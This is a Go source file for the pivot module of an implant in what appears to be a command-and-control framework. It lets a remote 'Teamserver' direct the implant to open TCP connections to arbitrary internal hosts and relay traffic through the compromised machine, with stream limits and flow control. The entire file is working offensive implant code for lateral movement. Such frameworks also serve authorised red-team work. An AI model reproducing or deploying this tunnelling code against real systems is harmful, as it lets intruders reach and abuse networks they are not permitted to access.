//go:build !ghost

package main

import (
	"errors"
	"fmt"
	"io"
	"log/slog"
	"net"
	"strconv"
	"sync"
	"time"

	"google.golang.org/protobuf/proto"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
	"github.com/cyberstrike/cyberstrike/internal/wire"
)

const (
	maxPivotStreams       = 64
	pivotSendBuffer       = 256
	maxPivotOutboundBytes = 4 << 20
	pivotReadBuffer       = 32 * 1024
	pivotInitialCredit    = 64 << 10
)

type implantPivotStream struct {
	id           uint32
	conn         net.Conn
	send         chan []byte
	done         chan struct{}
	closeOnce    sync.Once
	creditMu     sync.Mutex
	sendCredit   int64
	creditSignal chan struct{}
}

func (s *implantPivotStream) close() {
	s.closeOnce.Do(func() {
		close(s.done)
		_ = s.conn.Close()
	})
}

type implantPivot struct {
	mu            sync.Mutex
	logger        *slog.Logger
	streams       map[uint32]*implantPivotStream
	outbound      []*pb.Frame
	outboundBytes int
	seq           uint64
}

func newImplantPivot(logger *slog.Logger) *implantPivot {
	return &implantPivot{logger: logger, streams: make(map[uint32]*implantPivotStream)}
}

func (p *implantPivot) enqueue(streamID uint32, msg *pb.PivotMessage) error {
	payload, err := wire.MarshalDeterministic(msg)
	if err != nil {
		return err
	}
	p.mu.Lock()
	defer p.mu.Unlock()
	if p.outboundBytes+len(payload) > maxPivotOutboundBytes {
		return errors.New("pivot: outbound queue full")
	}
	p.seq++
	header := &pb.FrameHeader{
		Version: wire.FrameVersion, Type: pb.FrameType_FRAME_TYPE_PIVOT,
		Priority: pb.FramePriority_FRAME_PRIORITY_PIVOT, StreamId: uint64(streamID),
		Sequence: p.seq, PayloadSize: uint32(len(payload)),
	}
	p.outbound = append(p.outbound, &pb.Frame{Header: header, Payload: payload})
	p.outboundBytes += len(payload)
	return nil
}

func (p *implantPivot) DrainOutbound(maxFrames, maxBytes int) []*pb.Frame {
	p.mu.Lock()
	defer p.mu.Unlock()
	if len(p.outbound) == 0 {
		return nil
	}
	if maxFrames <= 0 {
		maxFrames = 32
	}
	if maxBytes <= 0 {
		maxBytes = 256 << 10
	}
	frames := make([]*pb.Frame, 0, maxFrames)
	bytes := 0
	n := 0
	for _, f := range p.outbound {
		if n >= maxFrames {
			break
		}
		if bytes > 0 && bytes+len(f.Payload) > maxBytes {
			break
		}
		frames = append(frames, f)
		bytes += len(f.Payload)
		n++
	}
	if n == 0 {
		return nil
	}
	p.outbound = p.outbound[n:]
	p.outboundBytes -= bytes
	if len(p.outbound) == 0 {
		p.outbound = nil
	}
	return frames
}

func (p *implantPivot) Active() int {
	p.mu.Lock()
	defer p.mu.Unlock()
	return len(p.streams)
}

func (p *implantPivot) Pending() bool {
	p.mu.Lock()
	defer p.mu.Unlock()
	return len(p.outbound) > 0
}

func (p *implantPivot) HandleFrame(frame *pb.Frame) error {
	if frame == nil || frame.GetHeader() == nil {
		return nil
	}
	var msg pb.PivotMessage
	if err := proto.Unmarshal(frame.GetPayload(), &msg); err != nil {
		return fmt.Errorf("pivot: bad frame: %w", err)
	}
	id := uint32(frame.GetHeader().GetStreamId())
	p.mu.Lock()
	s := p.streams[id]
	p.mu.Unlock()
	switch body := msg.Body.(type) {
	case *pb.PivotMessage_Open:
		go p.openStream(id, body.Open.GetHost(), body.Open.GetPort())
	case *pb.PivotMessage_Data:
		if s == nil {
			return nil
		}
		data := append([]byte(nil), body.Data.GetData()...)
		select {
		case s.send <- data:
		case <-s.done:
		default:
			p.resetStream(id)
		}
	case *pb.PivotMessage_Credit:
		if s != nil {
			s.addReadCredit(int64(body.Credit.GetCreditBytes()))
		}
	case *pb.PivotMessage_Close:
		p.logger.Debug("implant pivot close frame", "stream", id, "half_close", body.Close.GetHalfClose(), "is_reset", body.Close.GetIsReset())
		if s == nil {
			return nil
		}
		if body.Close.GetIsReset() {
			p.resetStream(id)
			return nil
		}
		// Enqueue a nil sentinel so the writer flushes all previously queued
		// DATA before calling CloseWrite on the target socket.
		select {
		case s.send <- nil:
		case <-s.done:
		default:
			p.resetStream(id)
		}
	case *pb.PivotMessage_OpenResult:
		// Server-to-implant open results are not used.
	}
	return nil
}

func (p *implantPivot) openStream(id uint32, host string, port uint32) {
	p.mu.Lock()
	if _, exists := p.streams[id]; exists {
		p.mu.Unlock()
		return
	}
	if len(p.streams) >= maxPivotStreams {
		p.mu.Unlock()
		_ = p.enqueue(id, &pb.PivotMessage{Body: &pb.PivotMessage_OpenResult{
			OpenResult: &pb.PivotOpenResult{Ok: false, Error: "stream limit reached"},
		}})
		return
	}
	p.mu.Unlock()

	address := net.JoinHostPort(host, strconv.FormatUint(uint64(port), 10))
	conn, err := net.DialTimeout("tcp", address, 10*time.Second)
	if err != nil {
		_ = p.enqueue(id, &pb.PivotMessage{Body: &pb.PivotMessage_OpenResult{
			OpenResult: &pb.PivotOpenResult{Ok: false, Error: err.Error()},
		}})
		return
	}
	s := &implantPivotStream{
		id: id, conn: conn, send: make(chan []byte, pivotSendBuffer), done: make(chan struct{}),
		sendCredit: pivotInitialCredit, creditSignal: make(chan struct{}, 1),
	}
	p.mu.Lock()
	if len(p.streams) >= maxPivotStreams {
		p.mu.Unlock()
		_ = conn.Close()
		_ = p.enqueue(id, &pb.PivotMessage{Body: &pb.PivotMessage_OpenResult{
			OpenResult: &pb.PivotOpenResult{Ok: false, Error: "stream limit reached"},
		}})
		return
	}
	p.streams[id] = s
	p.mu.Unlock()
	p.logger.Debug("implant pivot opened", "stream", id, "address", address)

	if err := p.enqueue(id, &pb.PivotMessage{Body: &pb.PivotMessage_OpenResult{
		OpenResult: &pb.PivotOpenResult{Ok: true},
	}}); err != nil {
		p.closeStream(id)
		return
	}
	go p.writeLoop(s)
	go p.readLoop(s)
}

func (p *implantPivot) writeLoop(s *implantPivotStream) {
	for {
		select {
		case <-s.done:
			return
		case data := <-s.send:
			if data == nil {
				if tcp, ok := s.conn.(*net.TCPConn); ok {
					_ = tcp.CloseWrite()
				}
				continue
			}
			_ = s.conn.SetWriteDeadline(time.Now().Add(15 * time.Second))
			if _, err := s.conn.Write(data); err != nil {
				p.logger.Debug("implant pivot write error", "stream", s.id, "err", err)
				p.resetStream(s.id)
				return
			}
			// The target socket consumed the bytes; return flow-control credit
			// to Teamserver only after the write succeeds.
			if err := p.enqueue(s.id, &pb.PivotMessage{
				Body: &pb.PivotMessage_Credit{Credit: &pb.PivotCredit{CreditBytes: uint32(len(data))}},
			}); err != nil {
				p.logger.Debug("implant pivot credit enqueue failed", "stream", s.id, "err", err)
				p.resetStream(s.id)
				return
			}
		}
	}
}

func (p *implantPivot) takeReadCredit(s *implantPivotStream, max int) (int, error) {
	for {
		s.creditMu.Lock()
		if s.sendCredit > 0 {
			allowed := int(s.sendCredit)
			if allowed > max {
				allowed = max
			}
			s.sendCredit -= int64(allowed)
			s.creditMu.Unlock()
			return allowed, nil
		}
		s.creditMu.Unlock()
		select {
		case <-s.creditSignal:
		case <-s.done:
			return 0, errors.New("pivot: stream closed while waiting for credit")
		}
	}
}

func (s *implantPivotStream) addReadCredit(n int64) {
	if n <= 0 {
		return
	}
	s.creditMu.Lock()
	s.sendCredit += n
	if s.sendCredit > pivotInitialCredit {
		s.sendCredit = pivotInitialCredit
	}
	s.creditMu.Unlock()
	select {
	case s.creditSignal <- struct{}{}:
	default:
	}
}

func (p *implantPivot) readLoop(s *implantPivotStream) {
	buf := make([]byte, pivotReadBuffer)
	for {
		allowed, cerr := p.takeReadCredit(s, len(buf))
		if cerr != nil {
			return
		}
		n, err := s.conn.Read(buf[:allowed])
		if n < allowed {
			s.addReadCredit(int64(allowed - n))
		}
		if n > 0 {
			data := append([]byte(nil), buf[:n]...)
			if enqErr := p.enqueue(s.id, &pb.PivotMessage{
				Body: &pb.PivotMessage_Data{Data: &pb.PivotData{Data: data}},
			}); enqErr != nil {
				p.resetStream(s.id)
				return
			}
		}
		if err != nil {
			p.logger.Debug("implant pivot read end", "stream", s.id, "err", err)
			if errors.Is(err, io.EOF) {
				_ = p.enqueue(s.id, &pb.PivotMessage{Body: &pb.PivotMessage_Close{
					Close: &pb.PivotClose{HalfClose: true},
				}})
			} else {
				_ = p.enqueue(s.id, &pb.PivotMessage{Body: &pb.PivotMessage_Close{
					Close: &pb.PivotClose{IsReset: true},
				}})
			}
			p.closeStream(s.id)
			return
		}
	}
}

func (p *implantPivot) resetStream(id uint32) {
	p.logger.Debug("implant pivot reset", "stream", id)
	_ = p.enqueue(id, &pb.PivotMessage{Body: &pb.PivotMessage_Close{
		Close: &pb.PivotClose{IsReset: true},
	}})
	p.closeStream(id)
}

func (p *implantPivot) closeStream(id uint32) {
	p.mu.Lock()
	s := p.streams[id]
	if s != nil {
		delete(p.streams, id)
	}
	p.mu.Unlock()
	if s != nil {
		s.close()
	}
}

func (p *implantPivot) CloseAll() {
	p.mu.Lock()
	streams := p.streams
	p.streams = make(map[uint32]*implantPivotStream)
	p.outbound = nil
	p.outboundBytes = 0
	p.mu.Unlock()
	for _, s := range streams {
		s.close()
	}
}
